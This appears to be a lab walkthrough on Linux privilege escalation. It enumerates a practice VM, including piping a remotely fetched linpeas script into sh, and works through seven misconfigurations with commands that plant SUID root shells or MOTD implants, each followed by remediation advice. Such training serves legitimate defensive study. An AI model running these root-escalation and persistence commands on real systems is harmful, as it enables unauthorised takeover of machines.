# VM FROZE ON V4 AND I COULD NOT SSH BACK IN, WILL RETRY LATER

# Phase 0 foothold and enumeration
A threat actor starts with what every attacker has after credential theft or phishing: an unprivileged shell. The first move is enumeration - mapping what is misconfigured, unusual, or writable. That is your Phase 0: find the seven deployed vectors before exploiting any of them.
## Connect and Confirm
SSH to `192.168..3.205` as `bthomas` on port `10001`:
```
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```
<img width="858" height="115" alt="image" src="https://github.com/user-attachments/assets/06100d9c-f895-4b0b-b247-6274e03e315b" />

## Automated Discovery: linpeas.sh
```
# from the victim shell
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```
* `curl` - downloads content of a URL
* `-s` - silent: hides progress and errors 
* `-L` - follows redirection
* Pipes into `sh` which is the shell program

Linpeas download and banner:<br>
<img width="876" height="617" alt="image" src="https://github.com/user-attachments/assets/12a59831-54d8-42b6-a7d9-6417e9136000" />


linpeas colours findings by likelihood - red/yellow items map directly to this lab:

linpeas section | Lab vector it reveals
-- | --
SUID binaries | V7 (/opt/lab/bin/python3 stands out from stock /usr/bin/*)
sudo (sudo -l output) | V2 (NOPASSWD: /usr/bin/find /opt/lab/tools/*)
Cron jobs & writable cron files | V1, V3, V4 (/etc/cron.d/lab-*, world-writable scripts, the missing agent binary)
Writable PATH dirs / PATH abuse | V5 (/etc/profile.d/lab-path.sh → /opt/lab/bin)
World-writable directories | V1, V4, V5, V6 (/opt/lab/bin 0777; V6's /etc/update-motd.d 777)
Credentials in files | (covered by general hunt; grep -r password /opt /var/www habit)

## Manual Enumeration
```
id; sudo -l                                     # who am I, what can I run as root?
find / -perm -4000 -type f 2>/dev/null          # SUID binaries          → V7
ls -la /etc/cron.d/ /etc/crontab                # root-scheduled jobs    → V1, V3, V4
grep -R "" /etc/cron.d/ 2>/dev/null             # which scripts root runs
find /opt /usr/local /etc -writable -type d 2>/dev/null   # writable dirs → V1, V4, V5, V6
find /opt /etc -writable -type f 2>/dev/null    # writable root-owned files → V3
cat /etc/profile.d/*.sh                         # PATH manipulation      → V5
```
| Commands | Output |
| - | - |
`find / -perm -4000 -type f` | search everything (/ = start at the top of the filesystem) for regular files (-type f) whose permission bits include octal 4000. Expected output: stock files like /usr/bin/sudo, /usr/bin/su, /usr/bin/mount - and, on this lab, the anomaly /opt/lab/bin/python3.
`2>/dev/null` | 2>... redirects errors; /dev/null is the "throw it away" device. Without this, find floods the screen with Permission denied for system folders you cannot read.
`ls -la /etc/cron.d/ /etc/crontab` | Long list (`ls -l`) of the scheduler's job files, including hidden files (`-a`)
`grep -R "" /etc/cron.d/` | `grep` searches for text; `-R` = recursive (walk into subfolders); the empty pattern "" matches every line. 
`find /opt /usr/local /etc -writable -type d` | the same find, but limited to those three roots, listing directories (`-type d`) that you may write to (`-writable`).
`find /opt /etc -writable -type f` | Regular files you can write to. A root-owned file that you can rewrite is V3.
`cat /etc/profile.d/*.sh` | cat prints file contents; `*.sh` is a glob: the shell expands it to every name ending in `.sh`. These files run at login and can set PATH - V5 hides here.

## find / -perm -4000 -type f 2>/dev/null
<img width="517" height="491" alt="image" src="https://github.com/user-attachments/assets/dac8ac49-af9c-4589-b256-0d0ea9298aee" />

## ls -la /etc/cron.d/ /etc/crontab
<img width="578" height="257" alt="image" src="https://github.com/user-attachments/assets/332f2a91-d306-4b4f-86e5-70f15bc3b0ac" />

## grep -R "" /etc/cron.d/ 2>/dev/null
<img width="886" height="578" alt="image" src="https://github.com/user-attachments/assets/cea8d5e1-f341-4572-9237-4f5543d5a989" />

## find /opt /usr/local /etc -writable -type d 2>/dev/null
<img width="616" height="52" alt="image" src="https://github.com/user-attachments/assets/27f61aee-7b66-482e-8ada-cb15090b7b1f" />

## find /opt /etc -writable -type f 2>/dev/null
<img width="517" height="152" alt="image" src="https://github.com/user-attachments/assets/102d55fb-2b0a-4d1e-9a49-fcbd4e9f26e9" />

## cat /etc/profile.d/*.sh
<img width="638" height="541" alt="image" src="https://github.com/user-attachments/assets/d42f926a-7647-4879-b151-ffb162588d7e" />


# V1 - Writable Directory + Root Cron (Script Hijack)
The misconfiguration: `/opt/lab/bin` is mode `0777`, and root runs `/opt/lab/bin/backup.sh` every 5 minutes via `/etc/cron.d/lab-backup`.
## Discovery
As bthomas, read the cron entry and the directory mode on your container.
```
cat /etc/cron.d/lab-backup
# Expected Output:
*/5 * * * * root /opt/lab/bin/backup.sh

ls -la /opt/lab/bin/
```
<img width="565" height="210" alt="image" src="https://github.com/user-attachments/assets/3457f13c-47bf-4ebc-89d3-0cc11774b685" />

## Exploitation
```
cat > /opt/lab/bin/backup.sh <<'EOF'
```
Write:
```
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```
<img width="490" height="72" alt="image" src="https://github.com/user-attachments/assets/7ec8829c-ac08-4a85-8aeb-da4c29564638" /><br>

* `#!/bin/bash` - the shebang: the first line of every script, telling the system which interpreter runs it.
* `cp /bin/bash /tmp/rootshell` - cp copies a file. Here it copies the system shell to /tmp/rootshell.
* `chmod u+s /tmp/rootshell` - chmod changes permission bits; u+s sets the SUID bit for the owner. Because this script runs as root, the copy is owned by root with SUID - a shell anyone can run with root euid.

Wait for the scheculer - up to **5 minutes**

```
/tmp/rootshell -p            # bash keeps euid 0 with -p
id                           
```
* `-p` makes bash keep its privileged effective UID instead of dropping to your real user.
* `id` prints `uid=0(root)`.

## Proof
<img width="887" height="435" alt="image" src="https://github.com/user-attachments/assets/b019628a-bde4-4974-98f9-a3e546105275" />

### Remediation
Never make root-owned scripts writable by others: scripts should be `0755` (owner write only), and script directories must be root-only writable (`0755`, owned by root). World-writable directories belong nowhere near anything root executes.

# V2 - sudo NOPASSWD Wildcard Command (find)
The misconfiguration: `/etc/sudoers.d/lab-find` grants group `lab` passwordless sudo for a pattern:
```
%lab ALL=(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*
```
`%lab` = the group lab<br>
`ALL` = on any host<br>
`(ALL)` = as any target user<br>
`NOPASSWD` = no password<br>
The rest is the only command line supposedly allowed.

## Discovery
```
sudo -l
```
`sudo -l` - lists what you may run with `sudo`.

<br><img width="852" height="152" alt="image" src="https://github.com/user-attachments/assets/c6c1926c-99f2-4045-b804-6dcae95afc77" />
## Exploitation
```
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
id
```
* `sudo find ...` - runs `find` as root, which the rule allows
* `-exec /bin/bash -p \;` - for each item found, run the command given. That command is `/bin/bash -p` - a root shell that keeps its privileged euid
* `\;` - tells -exec where the command ends.

## Proof
Inside the new shell, id prints uid=0(root).<br>
<img width="570" height="102" alt="image" src="https://github.com/user-attachments/assets/1e5d9400-51b6-41ce-9ff7-5399f2a08ce1" />

## Remediation 
No wildcards in sudoers command lists. Allow exact binaries with fixed arguments, or a reviewed wrapper script that runs the one thing users need. `sudo -l` is the first step in any enumeration.

# V3 - World-Writable Root Cron Script
The misconfiguration: `opt/lab/scripts/rotate.sh` is mode `0777` and is run by root every 5 minutes via `/etc/cron.d/lab-rotate`.

## Discovery
```
ls -la /opt/lab/scripts/rotate.sh
cat /etc/cron.d/lab-rotate
find / -perm -0002 -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev|run|tmp|var/tmp)'
```
* `-perm -0002` matches files with the "other write" bit set (world-writable).
* `grep -v -E '^/(proc|sys|dev|run|tmp|var/tmp)'` hides expected noisy paths (`-v` inverts the match, `-E` enables extended regex, `^` anchors to line start)

<img width="867" height="191" alt="image" src="https://github.com/user-attachments/assets/8480f129-81f5-4d3e-8c52-41f57d6d8513" />

## Exploitation
```
cat > /opt/lab/scripts/rotate.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```
the cron line is */5 * * * *, so root runs your code at the next 5-minute boundary, then:
```
/tmp/rootshell -p 
id
```
## Proof
The output of the script you created, /tmp/rootshell -p, id, and your hostname:<br>
<img width="873" height="301" alt="image" src="https://github.com/user-attachments/assets/d64f23c1-9ca6-410d-b93b-3200e7a20ed4" />

## Remediation
Root-run scripts must be owned by root and mode `0755`. Audit cron-referenced files for their modes regularly; a world-writable file referenced from `/etc/cron.d/` is an incident, not a finding.

# V4 - Missing Binary on a Writable Path
**The misconfiguration**: `/etc/cron.d/lab-agent` runs `/opt/lab/bin/agent`, which does not exist, inside the world-writable `/opt/lab/bin`.

**Weakness exploited**: Cron runs whatever is at that path, as root, regardless of who created it. A dangling reference in a location attackers control is an invitation to plant the binary.

## Discovery 
```
cat /etc/cron.d/lab-agent
ls -la /opt/lab/bin/agent
ls -ld /opt/lab/bin
```
* `ls -la /opt/lab/bin/agent` returning No such file or directory is the finding.
* `ls -ld` shows the directory's own attributes `(-d)` rather than its contents; `drwxrwxrwx` means you can create files there.

<img width="567" height="151" alt="image" src="https://github.com/user-attachments/assets/ef53b734-4404-48a0-a65a-55748e8b7c6d" />


## Exploitation
```
cat > /opt/lab/bin/agent <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

`chmod +x` is required because a new file has no execute bit and cron will not run a non-executable file. Wait up to 5 minutes, then:
```
/tmp/rootshell -p
id
```
## Proof 
Output of the agent script you created, `/tmp/rootshell -p`, `id`, and your hostname.<br>
<img width="685" height="287" alt="image" src="https://github.com/user-attachments/assets/49aad287-1299-4af1-975a-13c73296045c" />
## Remediation
Every binary referenced by cron must live in a root-only-writable directory. Monitor for schedule entries that reference missing files.

# V5 - Root PATH Hijack (profile.d)
**Misconfiguration:** `/etc/profile.d/lab-path.sh` prepends the world-writable `/opt/lab/bin` to login-shell PATH:
```
export PATH="/opt/lab/bin:$PATH"
```
## Discovery
```
cat /etc/profile.d/lab-path.sh
echo $PATH
ls -ld /opt/lab/bin
```
* `cat /etc/profile.d/lab-path.sh` - files in `/etc/profile.d/` run at every login, so their contents define the shared environment.
* `echo $PATH` - shows the search order for your shell: `/opt/lab/bin` first, then the standard directories.
* `ls -ld /opt/lab/bin` - confirms you can create files in that first-searched directory.

<img width="868" height="157" alt="image" src="https://github.com/user-attachments/assets/6bb6d144-3158-42ea-9ea3-d700d785d292" />

## Exploitation
```
cat > /opt/lab/bin/ls <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
exec /usr/bin/ls "$@"
EOF
chmod +x /opt/lab/bin/ls
```
* `exec /usr/bin/ls "$@"` - `exec` replaces this script with the real `/usr/bin/ls`. `"$@"` passes along every argument the user typed.
* `chmod +x /opt/lab/bin/ls` - `chmod +x` needed because a newly created file is not executable.

The payload fires the next time root starts a login shell - for example `su -`, `bash -l`, or a new SSH session as root - because that is when `/etc/profile.d/lab-path.sh` is applied and any bare `ls` resolves to your file:

```
ls -la /tmp/rootshell
/tmp/rootshell -p
id
```

## Proof

The output of the planted script in `/opt/lab/bin/`, `/tmp/rootshell -p`, `id`, and your hostname.<br>
[SCREENSHOT]

## Remediation
PATH for privileged shells must contain only trusted, root-owned directories. sudo does this for you via secure_path in sudoers; /etc/profile.d must be audited the same way. World-writable directories must never appear in any PATH that root inherits.



# V6 - World-Writable MOTD Directory
**Misconfiguration**: `/etc/update-motd.d/` is mode `0777`.

**Weakness exploited:** `pam_motd` rebuilds the login banner at every SSH login by running the scripts in this directory as root. A writable directory lets you add your own script, which then runs as root on every login until removed.

## Discovery
```
ls -ld /etc/update-motd.d/
ls -la /etc/update-motd.d/
```
Number prefixes (`00-`, `10-`, `90-`) set run order; a `99-` name runs last.

## Exploitation
### Drop the script into the MOTD directory.
```
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
```
### Trigger the next SSH login: Log in again
```
ssh -p 10001 bthomas@192.168.3.205
ls -la /tmp/rootshell
/tmp/rootshell -p
id
```

## Proof
One image showing the planted script output, the SSH login, `ls -la /tmp/rootshell`, `/tmp/rootshell -p`, `id`, and your hostname.<br>
[SCREENSHOT]

## Cleanup
Implant survives every login until removed:
```
rm /etc/update-motd.d/99-lab-pwn
```

## Remediation
`/etc/update-motd.d` must be `root:root 0755`. Anything else turns every login into a root execution event for all users.

# V7 - SUID Python Binary
**Misconfiguration:** `/opt/lab/bin/python3` is a full copy of Python 3.10 with the SUID bit set, owned by root.

**Weakness exploited:** SUID makes a program run with its owner's privileges. A general-purpose interpreter can open files and run commands, so a SUID Python is effectively a root shell. Legitimate SUID tools like `sudo` are written to drop privileges; interpreters are not.

## Discovery 
### List every SUID file on the system and look for the one that does not belong
```
find / -perm -4000 -type f 2>/dev/null
# Expected Output:
/usr/bin/sudo
/usr/bin/su
/usr/bin/mount
/opt/lab/bin/python3

ls -la /opt/lab/bin/python3
```
* Expected stock results: `/usr/bin/sudo`, `/usr/bin/su`, `/usr/bin/mount`
* The anomaly: `/opt/lab/bin/python3`. An interpreter is not on the legitimate SUID list, and it does not live in a standard path.

## Exploitation
```
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
```
* `-c` runs the following text as a Python program.
* Single quotes stop your shell from interpreting the Python code.
* `os.setuid(0)` promotes the real UID to 0; this is allowed because the effective UID is already 0 via SUID.
* `os.system("/bin/bash")` starts a shell inside that now-root process.

## Proof
One-liner, the id output (uid=0), and your hostname.
[SCREENSHOT]

## Remediation
Never set SUID on scripting interpreters; remove it with `chmod u-s /opt/lab/bin/python3`. Treat any SUID binary outside `/usr/bin`, `/usr/sbin`, `/bin`, `/sbin` with suspicion.

# Exploitation Summary 
| # | Vector | Discovery shortcut | Exploitation in one line | Wait |
| -- | -- | -- | -- | -- |
| V1 | Writable dir + root cron | `cat /etc/cron.d/lab-backup` | overwrite backup.sh | ≤5 min |
| V2 | sudo NOPASSWD find | `sudo -l` | sudo find … -exec /bin/bash -p \; | none | 
| V3 | Writable cron script | `find … -perm -0002` | overwrite rotate.sh | ≤5 min | 
| V4 | Missing cron binary | `cron refs nonexistent file` | plant /opt/lab/bin/agent | ≤5 min |
| V5 | Root PATH hijack | `cat /etc/profile.d/lab-path.sh` | plant /opt/lab/bin/ls | next root login shell |
| V6 | Writable MOTD dir | `ls -ld /etc/update-motd.d` | drop 99-lab-pwn script | next SSH login | 
| V7 | SUID Python | find / -perm -4000 | python3 -c 'os.setuid(0);…' | none | 
